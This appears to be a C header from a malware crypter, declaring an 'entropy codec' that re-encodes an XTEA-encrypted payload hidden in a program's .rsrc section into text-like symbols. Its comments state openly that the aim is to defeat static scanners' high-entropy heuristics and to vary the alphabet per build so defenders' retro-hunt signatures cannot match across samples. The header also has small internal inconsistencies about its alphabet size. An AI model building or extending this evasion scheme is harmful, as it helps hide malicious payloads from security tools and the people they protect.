#ifndef ENTROPY_CODEC_H
#define ENTROPY_CODEC_H

#include <Windows.h>

/*
 * ==========================================================================
 *  ENTROPY CODEC — nibble-to-text entropy shaping for the .rsrc payload blob
 *
 *  CZYM:  Each byte is split into quotient and remainder mod 24; both indices
 *         are mapped to symbols of a 24-symbol alphabet drawn from a 37-symbol
 *         pool (a-z, 0-9, space).  Encoded size = 2x decoded size.
 *
 *  DLACZEGO: A raw XTEA blob sits at ~7.99 bits/byte — the classic
 *         "high-entropy resource" heuristic every static scanner flags.
 *         After shaping, the resource measures ~4.6 bits/byte over printable
 *         text symbols, visually and statistically indistinguishable from
 *         text/config data at a glance.  The pool carries digits and space so
 *         the result is not a uniform wall of lowercase letters with no
 *         whitespace — that shape is itself a signature.
 *
 *         The alphabet is NOT a compile-time constant: a fixed 24-symbol
 *         set would be a cross-sample fingerprint — one charset regex
 *         retro-hunt would match every build ever made.  EntropyDeriveAlphabet
 *         draws a per-build subset from the pool, seeded by key_salt, so each
 *         build carries a different charset and no alphabet bytes appear in
 *         either binary.
 *
 *  JAK:    Builder runs EntropyEncode after XTEA (Phase 8.5); the metadata
 *         blobSize keeps the DECODED size, so Stub derives the encoded
 *         footprint as blobSize*2 and runs EntropyDecode in place of the old
 *         memcpy in GetPayloadFromResource. Both sides call
 *         EntropyDeriveAlphabet with the same key_salt first — the derivation
 *         is deterministic (xorshift64 over the 128-bit salt). 24 symbols keep
 *         24*24 >= 256, so two symbols per byte always suffice and the 2x
 *         invariant holds without a rejection loop.
 * ==========================================================================
 */

#ifdef __cplusplus
extern "C" {
#endif

/* key_salt: 16 bytes from PAYLOAD_METADATA.  outAlphabet: caller buffer,
 * 16 bytes — the first 16 of the 24 symbols; the remaining 8 are expanded
 * deterministically inside the codec (see EntropyExpand). */
void EntropyDeriveAlphabet(const BYTE* key_salt, BYTE* outAlphabet);

/* in: decoded bytes, inLen bytes.  out: caller buffer of inLen*2 bytes.
 * alphabet: 16 seeded symbols from EntropyDeriveAlphabet. */
void EntropyEncode(const BYTE* in, DWORD inLen, BYTE* out, const BYTE* alphabet);

/* in: encoded bytes (outLen*2).  out: caller buffer of outLen decoded bytes.
 * alphabet: 16 seeded symbols from EntropyDeriveAlphabet. */
void EntropyDecode(BYTE* out, const BYTE* in, DWORD outLen, const BYTE* alphabet);

#ifdef __cplusplus
}
#endif

#endif /* ENTROPY_CODEC_H */
